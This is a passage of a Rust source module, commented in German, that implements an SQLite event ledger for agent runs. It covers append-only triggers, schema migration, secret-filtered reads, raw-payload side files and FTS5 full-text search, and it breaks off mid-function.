//! SQLite-Umsetzung der Speicher-Traits. Einziges Modul, das rusqlite kennt.

use std::path::{Path, PathBuf};
use std::sync::{Mutex, MutexGuard};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use rusqlite::{Connection, OpenFlags, OptionalExtension, TransactionBehavior, params};

use kalnor_protokoll::kanonisch::{GENESIS_HASH, hash_wert, kanonisch};
use kalnor_protokoll::kette::pruefe_kette;
use kalnor_protokoll::lebenszyklus::{Lebenszyklus, uebergang_erlaubt};
use kalnor_protokoll::vertrag::pruefe_vertrag;
use kalnor_protokoll::{Ereignis, NeuesEreignis, RunId};

use crate::fehler::{EventStoreFehler, LaufFehler, LedgerFehler, ZustandsFehler};
use crate::suche::{
    MAX_ASSISTENT_ZEICHEN, MAX_FEHLER_ZEICHEN, MAX_SUCH_LIMIT, MAX_TASK_ZEICHEN, MAX_TOOL_ZEICHEN,
    SuchAnfrage, SuchDokument, SuchTreffer, aenderung_aus_ereignis, auftrag_vorschau,
    bm25_zu_rank_score, einzeilig, normalisiere_backend, sanitisiere_fts5_query, such_woerter,
    text_anhaengen,
};
use crate::typen::{LaufErgebnis, LaufKopf, LaufZustand, Lease, Uebergang};
use crate::{EventStore, LaufSpeicher, StateStore};

/// Unterstuetzte Schema-Version.
const SCHEMA_VERSION: i64 = 2;

const SCHEMA: &str = r#"
CREATE TABLE IF NOT EXISTS ereignis (
    run_id TEXT NOT NULL,
    seq INTEGER NOT NULL,
    kanonisch TEXT NOT NULL,
    PRIMARY KEY (run_id, seq)
) WITHOUT ROWID;

CREATE TABLE IF NOT EXISTS kopf (
    run_id TEXT PRIMARY KEY,
    last_seq INTEGER NOT NULL,
    head_hash TEXT NOT NULL,
    anzahl INTEGER NOT NULL
) WITHOUT ROWID;

CREATE TABLE IF NOT EXISTS lauf (
    run_id TEXT PRIMARY KEY,
    zustand TEXT NOT NULL,
    revision INTEGER NOT NULL,
    epoche INTEGER NOT NULL,
    lease_owner TEXT,
    lease_bis_ms INTEGER NOT NULL
) WITHOUT ROWID;

CREATE TABLE IF NOT EXISTS uebergang (
    run_id TEXT NOT NULL,
    revision INTEGER NOT NULL,
    von TEXT NOT NULL,
    nach TEXT NOT NULL,
    epoche INTEGER NOT NULL,
    owner TEXT NOT NULL,
    ts_ms INTEGER NOT NULL,
    PRIMARY KEY (run_id, revision)
) WITHOUT ROWID;

CREATE TRIGGER IF NOT EXISTS ereignis_kein_update
BEFORE UPDATE ON ereignis
BEGIN
    SELECT RAISE(ABORT, 'ereignis ist append-only');
END;

CREATE TRIGGER IF NOT EXISTS ereignis_kein_delete
BEFORE DELETE ON ereignis
BEGIN
    SELECT RAISE(ABORT, 'ereignis ist append-only');
END;

CREATE TRIGGER IF NOT EXISTS uebergang_kein_update
BEFORE UPDATE ON uebergang
BEGIN
    SELECT RAISE(ABORT, 'uebergang ist append-only');
END;

CREATE TRIGGER IF NOT EXISTS uebergang_kein_delete
BEFORE DELETE ON uebergang
BEGIN
    SELECT RAISE(ABORT, 'uebergang ist append-only');
END;

CREATE TRIGGER IF NOT EXISTS kopf_kein_delete
BEFORE DELETE ON kopf
BEGIN
    SELECT RAISE(ABORT, 'kopf ist append-only');
END;

CREATE TRIGGER IF NOT EXISTS kopf_nur_vorwaerts
BEFORE UPDATE ON kopf
WHEN NEW.last_seq != OLD.last_seq + 1 OR NEW.anzahl != OLD.anzahl + 1
BEGIN
    SELECT RAISE(ABORT, 'kopf darf nur um genau ein Ereignis vorruecken');
END;
"#;

/// Schema-Erweiterung v2: Volltextsuche (FTS5 ueber bereits geheimnisgefilterte Daten).
const SCHEMA_SUCHE: &str = r#"
CREATE TABLE IF NOT EXISTS run_search_doc (
    doc_id INTEGER PRIMARY KEY AUTOINCREMENT,
    run_id TEXT NOT NULL UNIQUE,
    backend TEXT NOT NULL DEFAULT '',
    cwd TEXT NOT NULL DEFAULT '',
    model TEXT NOT NULL DEFAULT '',
    started_ts TEXT NOT NULL DEFAULT '',
    updated_ts TEXT NOT NULL DEFAULT '',
    task TEXT NOT NULL DEFAULT '',
    assistant_text TEXT NOT NULL DEFAULT '',
    tool_text TEXT NOT NULL DEFAULT '',
    error_text TEXT NOT NULL DEFAULT ''
);

CREATE INDEX IF NOT EXISTS idx_run_search_doc_backend ON run_search_doc (backend);

CREATE VIRTUAL TABLE IF NOT EXISTS run_search_fts USING fts5(
    run_id,
    task,
    assistant_text,
    tool_text,
    error_text,
    content='run_search_doc',
    content_rowid='doc_id',
    tokenize='unicode61'
);

CREATE TRIGGER IF NOT EXISTS run_search_doc_ai AFTER INSERT ON run_search_doc BEGIN
    INSERT INTO run_search_fts(rowid, run_id, task, assistant_text, tool_text, error_text)
    VALUES (new.doc_id, new.run_id, new.task, new.assistant_text, new.tool_text, new.error_text);
END;

CREATE TRIGGER IF NOT EXISTS run_search_doc_ad AFTER DELETE ON run_search_doc BEGIN
    INSERT INTO run_search_fts(run_search_fts, rowid, run_id, task, assistant_text, tool_text, error_text)
    VALUES ('delete', old.doc_id, old.run_id, old.task, old.assistant_text, old.tool_text, old.error_text);
END;

CREATE TRIGGER IF NOT EXISTS run_search_doc_au AFTER UPDATE OF run_id, task, assistant_text, tool_text, error_text ON run_search_doc BEGIN
    INSERT INTO run_search_fts(run_search_fts, rowid, run_id, task, assistant_text, tool_text, error_text)
    VALUES ('delete', old.doc_id, old.run_id, old.task, old.assistant_text, old.tool_text, old.error_text);
    INSERT INTO run_search_fts(rowid, run_id, task, assistant_text, tool_text, error_text)
    VALUES (new.doc_id, new.run_id, new.task, new.assistant_text, new.tool_text, new.error_text);
END;
"#;

/// SQLite-Speicher, der beide Traits umsetzt.
///
/// Entwurf: eine einzige `Connection` hinter einem `Mutex`. Unter dem Lock
/// wird nur gelesen und kopiert; Parsen und Hashen laufen nach dem Freigeben
/// des Locks, damit lange Pruefungen keine Schreiber blockieren.
pub struct SqliteLedger {
    verbindung: Mutex<Connection>,
    /// Ordner der Roh-Kopien geschwaerzter Ereignisse (`<ledger-ordner>/roh-text`).
    roh_verzeichnis: Option<PathBuf>,
}

/// Ordner der Roh-Kopien neben der Ledger-Datei.
fn roh_ordner_zu(pfad: &Path) -> PathBuf {
    pfad.parent()
        .map_or_else(|| PathBuf::from("roh-text"), |p| p.join("roh-text"))
}

/// Ein Lauf in der Tabelle `lauf`.
struct LaufZeile {
    zustand: String,
    revision: i64,
    epoche: i64,
    lease_owner: Option<String>,
    lease_bis_ms: i64,
}

fn dateispeicher_pruefen() -> Result<(), LedgerFehler> {
    if cfg!(windows) {
        return Err(LedgerFehler::Oeffnen(
            "Dateibasierte Ledger sind unter Windows ohne geprueften NTFS-Dateischutz nicht verfuegbar"
                .to_owned(),
        ));
    }
    Ok(())
}

impl SqliteLedger {
    /// Expliziter, fluechtiger Speicher fuer synthetische Windows-Tests.
    /// Keine Dateioeffnung, keine Rohablage und kein Produktiv-Fallback.
    #[cfg(all(windows, any(test, feature = "test-fixture")))]
    #[doc(hidden)]
    pub fn synthetischer_testspeicher() -> Result<Self, LedgerFehler> {
        let mut verbindung = Connection::open_in_memory()
            .map_err(|fehler| LedgerFehler::Oeffnen(fehler.to_string()))?;
        verbindung.execute_batch("PRAGMA temp_store = MEMORY;")?;
        einrichten(&mut verbindung)?;
        Ok(Self {
            verbindung: Mutex::new(verbindung),
            roh_verzeichnis: None,
        })
    }

    /// Oeffnet (oder erzeugt) die Datenbank unter `pfad`.
    pub fn oeffnen(pfad: impl AsRef<Path>) -> Result<Self, LedgerFehler> {
        dateispeicher_pruefen()?;
        let mut verbindung = Connection::open(pfad.as_ref())
            .map_err(|fehler| LedgerFehler::Oeffnen(fehler.to_string()))?;
        verbindung.busy_timeout(BUSY_FRIST)?;
        wal_einschalten(&verbindung)?;
        verbindung.execute_batch("PRAGMA synchronous = FULL;")?;
        einrichten(&mut verbindung)?;
        Ok(Self {
            verbindung: Mutex::new(verbindung),
            roh_verzeichnis: Some(roh_ordner_zu(pfad.as_ref())),
        })
    }

    /// Oeffnet eine bestehende Datenbank ausschliesslich lesend.
    ///
    /// Es werden weder Datei noch Schema angelegt; WAL und Schema-Einrichtung
    /// bleiben aus, damit kein Schreibzugriff entsteht.
    pub fn oeffnen_nur_lesen(pfad: impl AsRef<Path>) -> Result<Self, LedgerFehler> {
        dateispeicher_pruefen()?;
        let pfad = pfad.as_ref();
        if !pfad.is_file() {
            return Err(LedgerFehler::Fehlt {
                pfad: pfad.display().to_string(),
            });
        }
        let verbindung = Connection::open_with_flags(
            pfad,
            OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_NO_MUTEX,
        )
        .map_err(|fehler| LedgerFehler::Oeffnen(fehler.to_string()))?;
        verbindung.busy_timeout(BUSY_FRIST)?;
        Ok(Self {
            verbindung: Mutex::new(verbindung),
            roh_verzeichnis: Some(roh_ordner_zu(pfad)),
        })
    }

    /// Ereignisse so, wie sie in der Datenbank stehen: Freitext geschwaerzt.
    /// Fuer Anzeige und Ausgabe; funktionale Leser nutzen `ereignisse`
    /// (Rohtext).
    pub fn ereignisse_gefiltert(&self, run_id: &RunId) -> Result<Vec<Ereignis>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            lese_rohe_ereignisse(&verbindung, run_id)?
        };
        // Beim Lesen erneut filtern: auch Altbestand (vor dem Filter geschrieben).
        rohe.iter()
            .map(|text| {
                let mut wert: serde_json::Value = serde_json::from_str(text)?;
                if let Some(payload) = wert.get("payload") {
                    wert["payload"] = kalnor_geheimnis::filtern_wert(payload);
                }
                serde_json::from_value(wert).map_err(EventStoreFehler::from)
            })
            .collect()
    }

    /// Haengt die Roh-Payload (vor der Schwaerzung) an die Roh-Kopie des
    /// Laufs an, gebunden an den Hash des gespeicherten (geschwaerzten)
    /// Ereignisses. Nur Ereignisse, in denen die Schwaerzung etwas geaendert
    /// hat. Rechte 0600, Ordner 0700. Schreibfehler werden gewarnt (Rueckfall
    /// auf den geschwaerzten Text); ein fehlendes Zeilenende am Dateiende wird
    /// vorangestellt, damit eine abgebrochene Zeile die neue nicht ansteckt.
    #[cfg(not(windows))]
    fn roh_ablegen(&self, run_id: &RunId, seq: u64, hash: &str, roh: &serde_json::Value) {
        use std::io::Write;
        use std::os::unix::fs::{DirBuilderExt, FileExt, OpenOptionsExt};
        let Some(ordner) = &self.roh_verzeichnis else {
            return;
        };
        let pfad = ordner.join(format!("{}.jsonl", run_id.as_str()));
        let ergebnis = (|| -> std::io::Result<()> {
            std::fs::DirBuilder::new()
                .recursive(true)
                .mode(0o700)
                .create(ordner)?;
            let mut datei = std::fs::OpenOptions::new()
                .create(true)
                .read(true)
                .append(true)
                .mode(0o600)
                .open(&pfad)?;
            let laenge = datei.metadata()?.len();
            let mut zeile = String::new();
            if laenge > 0 {
                let mut letztes = [0_u8; 1];
                datei.read_exact_at(&mut letztes, laenge - 1)?;
                if letztes[0] != b'\n' {
                    zeile.push('\n');
                }
            }
            zeile.push_str(
                &serde_json::json!({"seq": seq, "hash": hash, "payload": roh}).to_string(),
            );
            zeile.push('\n');
            datei.write_all(zeile.as_bytes())
        })();
        if let Err(fehler) = ergebnis {
            eprintln!(
                "Warnung: Roh-Kopie {} nicht schreibbar ({fehler}); es gilt der geschwärzte Text",
                pfad.display()
            );
        }
    }

    /// Liest die Roh-Zeilen eines Laufs (`seq` -> (Hash, Payload)); kaputte
    /// Zeilen werden uebergangen.
    fn roh_lesen(
        &self,
        run_id: &RunId,
    ) -> std::collections::HashMap<u64, Vec<(String, serde_json::Value)>> {
        let mut aus: std::collections::HashMap<u64, Vec<(String, serde_json::Value)>> =
            std::collections::HashMap::new();
        let Some(ordner) = &self.roh_verzeichnis else {
            return aus;
        };
        let Ok(text) = std::fs::read_to_string(ordner.join(format!("{}.jsonl", run_id.as_str())))
        else {
            return aus;
        };
        for zeile in text.lines() {
            if let Ok(serde_json::Value::Object(mut o)) = serde_json::from_str(zeile)
                && let (Some(seq), Some(hash), Some(payload)) = (
                    o.get("seq").and_then(serde_json::Value::as_u64),
                    o.get("hash")
                        .and_then(serde_json::Value::as_str)
                        .map(str::to_owned),
                    o.remove("payload"),
                )
            {
                aus.entry(seq).or_default().push((hash, payload));
            }
        }
        aus
    }

    /// `run_started`-Ereignisse aller Ketten (Backend `chain`) ueber eine
    /// Abfrage, ohne die Ereignisse aller Laeufe zu laden. Ein Treffer des
    /// Textfilters wird nach dem Parsen noch auf Typ und Backend geprueft.
    pub fn ketten_starts(&self) -> Result<Vec<Ereignis>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            let mut anfrage = verbindung.prepare(
                "SELECT kanonisch FROM ereignis WHERE kanonisch LIKE '%\"type\":\"run_started\"%' \
                 AND kanonisch LIKE '%\"backend\":\"chain\"%'",
            )?;
            let zeilen = anfrage.query_map([], |zeile| zeile.get::<_, String>(0))?;
            zeilen.collect::<Result<Vec<_>, _>>()?
        };
        let mut aus = Vec::new();
        for text in &rohe {
            let e: Ereignis = serde_json::from_str(text).map_err(EventStoreFehler::from)?;
            if matches!(&e.payload, kalnor_protokoll::Payload::RunStarted(g) if g.backend == "chain")
            {
                aus.push(e);
            }
        }
        Ok(aus)
    }

    /// `quota_observed`-Ereignisse aller Laeufe ueber eine Abfrage, ohne die Ereignisse
    /// aller Laeufe zu laden (rein lesend; Router-Vorschau, O9). Ein Treffer des
    /// Textfilters wird nach dem Parsen noch auf den Typ geprueft. Die Reihenfolge ist
    /// nicht zugesagt: Aufrufer ordnen nach `observed_at`.
    pub fn quota_beobachtungen(&self) -> Result<Vec<Ereignis>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            let mut anfrage = verbindung.prepare(
                "SELECT kanonisch FROM ereignis WHERE kanonisch LIKE '%\"type\":\"quota_observed\"%'",
            )?;
            let zeilen = anfrage.query_map([], |zeile| zeile.get::<_, String>(0))?;
            zeilen.collect::<Result<Vec<_>, _>>()?
        };
        let mut aus = Vec::new();
        for text in &rohe {
            let e: Ereignis = serde_json::from_str(text).map_err(EventStoreFehler::from)?;
            if matches!(&e.payload, kalnor_protokoll::Payload::QuotaObserved(_)) {
                aus.push(e);
            }
        }
        Ok(aus)
    }

    /// Alle `task_submitted`- und `run_started`-Ereignisse (kanonisch/geschwaerzt)
    /// ueber eine Abfrage, ohne restliche Ereignisse aller Laeufe zu laden.
    pub fn beziehungs_ereignisse(&self) -> Result<Vec<Ereignis>, EventStoreFehler> {
        let rohe = {
            let verbindung = sperre_event(&self.verbindung)?;
            let mut anfrage = verbindung.prepare(
                "SELECT kanonisch FROM ereignis \
                 WHERE kanonisch LIKE '%\"type\":\"task_submitted\"%' \
                    OR kanonisch LIKE '%\"type\":\"run_started\"%' \
                 ORDER BY run_id, seq",
            )?;
            let zeilen = anfrage.query_map([], |zeile| zeile.get::<_, String>(0))?;
            zeilen.collect::<Result<Vec<_>, _>>()?
        };
        let mut aus = Vec::new();
        for text in &rohe {
            let e: Ereignis = serde_json::from_str(text).map_err(EventStoreFehler::from)?;
            if matches!(
                &e.payload,
                kalnor_protokoll::Payload::TaskSubmitted(_)
                    | kalnor_protokoll::Payload::RunStarted(_)
            ) {
                aus.push(e);
            }
        }
        Ok(aus)
    }

    /// Hoechste vorhandene Ereignis-Sequenz je `run_id` ueber eine einzelne Index-Abfrage.
    pub fn lauf_max_seqs(
        &self,
    ) -> Result<std::collections::HashMap<String, u64>, EventStoreFehler> {
        let verbindung = sperre_event(&self.verbindung)?;
        let mut anfrage =
            verbindung.prepare("SELECT run_id, MAX(seq) FROM ereignis GROUP BY run_id")?;
        let zeilen = anfrage.query_map([], |zeile| {
            Ok((zeile.get::<_, String>(0)?, zeile.get::<_, i64>(1)?))
        })?;
        let mut aus = std::collections::HashMap::new();
        for zeile in zeilen {
            let (run_id, max_seq) = zeile?;
            let seq = u64::try_from(max_seq).map_err(|_| {
                EventStoreFehler::Intern(format!(
                    "ungueltige Sequenznummer {max_seq} fuer Lauf {run_id}"
                ))
            })?;
            aus.insert(run_id, seq);
        }
        Ok(aus)
    }

    /// Liefert alle Lauf-Zustaende, nach Run-ID sortiert.
    pub fn alle_zustaende(&self) -> Result<Vec<LaufZustand>, ZustandsFehler> {
        let verbindung = sperre_zustand(&self.verbindung)?;
        let mut anfrage = verbindung.prepare(
            "SELECT run_id, zustand, revision, epoche, lease_owner, lease_bis_ms \
             FROM lauf ORDER BY run_id",
        )?;
        let zeilen = anfrage.query_map([], |zeile| {
            Ok((
                zeile.get::<_, String>(0)?,
                zeile.get::<_, String>(1)?,
                zeile.get::<_, i64>(2)?,
                zeile.get::<_, i64>(3)?,
                zeile.get::<_, Option<String>>(4)?,
                zeile.get::<_, i64>(5)?,
            ))
        })?;
        let mut ergebnis = Vec::new();
        for zeile in zeilen {
            let (run_id, zustand, revision, epoche, lease_owner, lease_bis_ms) = zeile?;
            let run_id = RunId::parse(&run_id).map_err(|_| {
                ZustandsFehler::Intern(format!("ungueltige Lauf-ID in der Datenbank: {run_id}"))
            })?;
            ergebnis.push(zeile_zu_laufzustand(
                &run_id,
                &LaufZeile {
                    zustand,
                    revision,
                    epoche,
                    lease_owner,
                    lease_bis_ms,
                },
            )?);
        }
        Ok(ergebnis)
    }

    /// Prueft, ob der SQLite-FTS5-Suchindex (`run_search_fts`) im Schema vorhanden ist.
    pub fn hat_suchindex(&self) -> Result<bool, EventStoreFehler> {
        let verbindung = sperre_event(&self.verbindung)?;
        hat_suchindex_auf_verbindung(&verbindung).map_err(EventStoreFehler::from)
    }

    /// Volltextsuche ueber alle Laeufe (Auftraege, Antworten, Tool-Ziele und Fehler)
    /// mit sicherer FTS5-Query-Bereinigung, optionalem Backend-/Projektfilter,
    /// BM25-Ranking und kompakten Snippets.
    ///
    /// Auf einer nur-lesend geoeffneten v1-Datenbank ohne `run_search_fts` faellt
    /// die Suche schreibfrei auf einen geheimnisgefilterten Scan zurueck.
    pub fn suche(&self, anfrage: &SuchAnfrage) -> Result<Vec<SuchTreffer>, EventStoreFehler> {
        let Some(fts_query) = sanitisiere_fts5_query(&anfrage.query) else {
            return Ok(Vec::new());
        };
        let limit = anfrage.limit.clamp(1, MAX_SUCH_LIMIT);
        let backend_filter = anfrage
            .backend
            .as_deref()
            .map(normalisiere_backend)
            .filter(|b| !b.is_empty());
        let projekt_filter = anfrage
            .projekt
            .as_deref()
            .map(str::trim)
            .filter(|p| !p.is_empty())
            .map(str::to_owned);

        let verbindung = sperre_event(&self.verbindung)?;
        if !hat_suchindex_auf_verbindung(&verbindung)? {
            return suche_ohne_fts(
                &verbindung,
                &anfrage.query,
                limit,
                backend_filter.as_deref(),
                projekt_filter.as_deref(),
            );
        }

        let mut stmt = verbindung.prepare(
            "SELECT
                 d.run_id,
                 d.backend,
                 d.model,
                 d.cwd,
                 COALESCE(l.zustand, 'unknown') AS zustand,
                 d.started_ts,
                 d.updated_ts,
                 d.task,
                 snippet(run_search_fts, 1, '«', '»', '…', 20) AS snip_task,
                 snippet(run_search_fts, 2, '«', '»', '…', 24) AS snip_assistant,
                 snippet(run_search_fts, 3, '«', '»', '…', 20) AS snip_tool,
                 snippet(run_search_fts, 4, '«', '»', '…', 20) AS snip_error,
                 snippet(run_search_fts, 0, '«', '»', '…', 12) AS snip_run_id,
                 bm25(run_search_fts, 3.0, 4.0, 2.0, 1.5, 1.0) AS score
             FROM run_search_fts
             JOIN run_search_doc d ON d.doc_id = run_search_fts.rowid
             LEFT JOIN lauf l ON l.run_id = d.run_id
             WHERE run_search_fts MATCH ?1
               AND (?2 IS NULL OR lower(d.backend) = lower(?2))
               AND (?3 IS NULL OR instr(lower(d.cwd), lower(?3)) > 0 OR instr(d.cwd, ?3) > 0)
             ORDER BY score ASC, d.updated_ts DESC, d.run_id DESC
             LIMIT ?4",
        )?;
        let limit_i64 = event_u64_zu_i64(limit as u64)?;
        let zeilen = stmt.query_map(
            params![fts_query, backend_filter, projekt_filter, limit_i64],
            |zeile| {
                Ok((
                    zeile.get::<_, String>(0)?,
                    zeile.get::<_, String>(1)?,
                    zeile.get::<_, String>(2)?,
                    zeile.get::<_, String>(3)?,
                    zeile.get::<_, String>(4)?,
                    zeile.get::<_, String>(5)?,
                    zeile.get::<_, String>(6)?,
                    zeile.get::<_, String>(7)?,
                    zeile.get::<_, String>(8)?,
                    zeile.get::<_, String>(9)?,
                    zeile.get::<_, String>(10)?,
                    zeile.get::<_, String>(11)?,
                    zeile.get::<_, String>(12)?,
                    zeile.get::<_, f64>(13)?,
                ))
            },
        )?;
        let mut treffer = Vec::new();
        for zeile in zeilen {
            let (
                run_id,
                backend,
                model,
                cwd,
                state,
                started_ts,
                updated_ts,
                task,
                snip_task,
                snip_assistant,
                snip_tool,
                snip_error,
                snip_run_id,
                score,
            ) = zeile?;
            let (matched_field, roh_snippet) = waehle_snippet(
                &snip_task,
                &snip_assistant,
                &snip_tool,
                &snip_error,
                &snip_run_id,
            );
            let snippet = kalnor_geheimnis::filtern(&einzeilig(roh_snippet));
            let task_preview = kalnor_geheimnis::filtern(&auftrag_vorschau(&task));
            treffer.push(SuchTreffer {
                run_id,
                backend: if backend.is_empty() {
                    "unknown".to_owned()
                } else {
                    backend
                },
                model: if model.is_empty() {
                    "unknown".to_owned()
                } else {
                    model
                },
                cwd,
                state,
                started_ts,
                updated_ts,
                task_preview,
                snippet,
                matched_field: matched_field.to_owned(),
                rank_score: bm25_zu_rank_score(score),
            });
        }
        Ok(treffer)
    }
}

impl From<rusqlite::Error> for LedgerFehler {
    fn from(fehler: rusqlite::Error) -> Self {
        LedgerFehler::Einrichten(fehler.to_string())
    }
}

impl From<rusqlite::Error> for EventStoreFehler {
    fn from(fehler: rusqlite::Error) -> Self {
        EventStoreFehler::Sqlite(fehler.to_string())
    }
}

impl From<rusqlite::Error> for ZustandsFehler {
    fn from(fehler: rusqlite::Error) -> Self {
        ZustandsFehler::Sqlite(fehler.to_string())
    }
}

/// Frist fuer gesperrte Datenbanken, auch beim Wechsel in WAL.
const BUSY_FRIST: Duration = Duration::from_secs(10);

/// Schaltet WAL ein. Der Wechsel des Journalmodus beachtet busy_timeout
/// nicht zuverlaessig, wenn mehrere Prozesse eine frische Datei oeffnen;
/// deshalb wird bei SQLITE_BUSY bis zur Frist wiederholt.
fn wal_einschalten(verbindung: &Connection) -> Result<(), LedgerFehler> {
    let frist = std::time::Instant::now() + BUSY_FRIST;
    loop {
        match verbindung.query_row("PRAGMA journal_mode = WAL", [], |zeile| {
            zeile.get::<_, String>(0)
        }) {
            Ok(modus) if modus.eq_ignore_ascii_case("wal") => return Ok(()),
            Ok(modus) => {
                return Err(LedgerFehler::Einrichten(format!(
                    "Journalmodus WAL nicht moeglich, ist {modus}"
                )));
            }
            Err(fehler) if ist_busy(&fehler) && std::time::Instant::now() < frist => {
                std::thread::sleep(Duration::from_millis(5));
            }
            Err(fehler) => return Err(fehler.into()),
        }
    }
}

fn ist_busy(fehler: &rusqlite::Error) -> bool {
    matches!(
        fehler.sqlite_error_code(),
        Some(rusqlite::ErrorCode::DatabaseBusy | rusqlite::ErrorCode::DatabaseLocked)
    )
}

/// Legt das Schema an und migriert aeltere Datenbanken atomar. Die Version wird
/// innerhalb der Schreibtransaktion gelesen, damit zwei gleichzeitig oeffnende
/// Prozesse sie nicht doppelt ausfuehren.
fn einrichten(verbindung: &mut Connection) -> Result<(), LedgerFehler> {
    let tx = verbindung.transaction_with_behavior(TransactionBehavior::Immediate)?;
    let version: i64 = tx.query_row("PRAGMA user_version", [], |zeile| zeile.get(0))?;
    if version > SCHEMA_VERSION {
        return Err(LedgerFehler::ZuNeueDatenbank {
            version,
            unterstuetzt: SCHEMA_VERSION,
        });
    }
    if version == 0 {
        tx.execute_batch(SCHEMA)?;
        tx.execute_batch(SCHEMA_SUCHE)?;
        tx.execute_batch("PRAGMA user_version = 2;")?;
    } else if version == 1 {
        tx.execute_batch(SCHEMA_SUCHE)?;
        backfill_suche(&tx)?;
        tx.execute_batch("PRAGMA user_version = 2;")?;
    }
    tx.commit()?;
    Ok(())
}

fn hat_suchindex_auf_verbindung(verbindung: &Connection) -> Result<bool, rusqlite::Error> {
    let vorhanden: Option<i64> = verbindung
        .query_row(
            "SELECT 1 FROM sqlite_master WHERE type = 'table' AND name = 'run_search_fts'",
            [],
            |zeile| zeile.get(0),
        )
        .optional()?;
    Ok(vorhanden.is_some())
}

fn waehle_snippet<'a>(
    snip_task: &'a str,
    snip_assistant: &'a str,
    snip_tool: &'a str,
    snip_error: &'a str,
    snip_run_id: &'a str,
) -> (&'static str, &'a str) {
    let kandidaten = [
        ("task", snip_task),
        ("assistant_text", snip_assistant),
        ("tool_text", snip_tool),
        ("error_text", snip_error),
        ("run_id", snip_run_id),
    ];
    for (feld, snip) in kandidaten {
        if snip.contains('«') {
            return (feld, snip);
        }
    }
    for (feld, snip) in kandidaten {
        if !snip.trim().is_empty() {
            return (feld, snip);
        }
    }
    ("task", "")
}

/// Parst ein gespeichertes Ereignis aus `ereignis.kanonisch` und wendet den
/// Geheimnisfilter erneut auf `payload` an (Schutz auch fuer Altbestand).
fn ereignis_gefiltert_parsen(kanonisch: &str) -> Option<Ereignis> {
    let mut wert: serde_json::Value = serde_json::from_str(kanonisch).ok()?;
    if let Some(payload) = wert.get("payload") {
        wert["payload"] = kalnor_geheimnis::filtern_wert(payload);
    }
    serde_json::from_value(wert).ok()
}

/// Fuellt `run_search_doc` (und per Trigger `run_search_fts`) beim Upgrade von
/// Schema v1 auf v2 einmalig aus den bestehenden, geheimnisgefilterten Ereignissen.
fn backfill_suche(tx: &Connection) -> Result<(), LedgerFehler> {
    let mut stmt = tx.prepare("SELECT run_id, kanonisch FROM ereignis ORDER BY run_id, seq")?;
    let mut zeilen = stmt.query([])?;
    let mut aktueller_lauf: Option<SuchDokument> = None;

    while let Some(zeile) = zeilen.next()? {
        let run_id: String = zeile.get(0)?;
        let kanonisch: String = zeile.get(1)?;
        let Some(ereignis) = ereignis_gefiltert_parsen(&kanonisch) else {
            continue;
        };
        let Some(aenderung) = aenderung_aus_ereignis(&ereignis) else {
            continue;
        };
        let wechseln = aktueller_lauf
            .as_ref()
            .is_some_and(|doc| doc.run_id != run_id);
        if wechseln && let Some(doc) = aktueller_lauf.take() {
            speichere_suchdokument(tx, &doc)?;
        }
        let doc = aktueller_lauf.get_or_insert_with(|| SuchDokument::neu(run_id));
        doc.uebernehme(&aenderung);
    }
    if let Some(doc) = aktueller_lauf {
        speichere_suchdokument(tx, &doc)?;
    }
    Ok(())
}

fn speichere_suchdokument(
    verbindung: &Connection,
    doc: &SuchDokument,
) -> Result<(), rusqlite::Error> {
    verbindung.execute(
        "INSERT OR REPLACE INTO run_search_doc
             (run_id, backend, cwd, model, started_ts, updated_ts,
              task, assistant_text, tool_text, error_text)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10)",
        params![
            doc.run_id,
            doc.backend,
            doc.cwd,
            doc.model,
            doc.started_ts,
            doc.updated_ts,
            doc.task,
            doc.assistant_text,
            doc.tool_text,
            doc.error_text,
        ],
    )?;
    Ok(())
}

/// Pflegt `run_search_doc` (und per Trigger `run_search_fts`) inkrementell fuer
/// ein neu geschriebenes, bereits geheimnisgefiltertes Ereignis.
fn indexiere_ereignis(
    verbindung: &Connection,
    ereignis: &Ereignis,
) -> Result<(), EventStoreFehler> {
    let Some(aenderung) = aenderung_aus_ereignis(ereignis) else {
        return Ok(());
    };
    let bestehend: Option<SuchDokument> = verbindung
        .query_row(
            "SELECT run_id, backend, model, cwd, started_ts, updated_ts,
                    task, assistant_text, tool_text, error_text
             FROM run_search_doc
             WHERE run_id = ?1",
            params![ereignis.run_id],
            |zeile| {
                Ok(SuchDokument {
                    run_id: zeile.get(0)?,
                    backend: zeile.get(1)?,
                    model: zeile.get(2)?,
                    cwd: zeile.get(3)?,
                    started_ts: zeile.get(4)?,
                    updated_ts: zeile.get(5)?,
                    task: zeile.get(6)?,
                    assistant_text: zeile.get(7)?,
                    tool_text: zeile.get(8)?,
                    error_text: zeile.get(9)?,
                })
            },
        )
        .optional()?;

    let Some(mut doc) = bestehend else {
        let mut neu = SuchDokument::neu(ereignis.run_id.clone());
        neu.uebernehme(&aenderung);
        speichere_suchdokument(verbindung, &neu)?;
        return Ok(());
    };

    let mut meta_geaendert = false;
    if doc.started_ts.is_empty() && !aenderung.ts.is_empty() {
        doc.started_ts.clone_from(&aenderung.ts);
        meta_geaendert = true;
    }
    if doc.updated_ts != aenderung.ts && !aenderung.ts.is_empty() {
        doc.updated_ts.clone_from(&aenderung.ts);
        meta_geaendert = true;
    }
    if let Some(backend) = &aenderung.backend
        && !backend.is_empty()
        && doc.backend != *backend
    {
        doc.backend.clone_from(backend);
        meta_geaendert = true;
    }
    if let Some(model) = &aenderung.model
        && !model.is_empty()
        && doc.model != *model
    {
        doc.model.clone_from(model);
        meta_geaendert = true;
    }
    if let Some(cwd) = &aenderung.cwd
        && !cwd.is_empty()
        && doc.cwd != *cwd
    {
        doc.cwd.clone_from(cwd);
        meta_geaendert = true;
    }

    let mut text_geaendert = false;
    if aenderung.hat_text() {
        if let Some(task) = &aenderung.task {
            text_geaendert |= text_anhaengen(&mut doc.task, task, MAX_TASK_ZEICHEN);
        }
        if let Some(text) = &aenderung.assistant_text {
            text_geaendert |= text_anhaengen(&mut doc.assistant_text, text, MAX_ASSISTENT_ZEICHEN);
        }
        if let Some(tool) = &aenderung.tool_text {
            text_geaendert |= text_anhaengen(&mut doc.tool_text, tool, MAX_TOOL_ZEICHEN);
        }
        if let Some(fehler) = &aenderung.error_text {
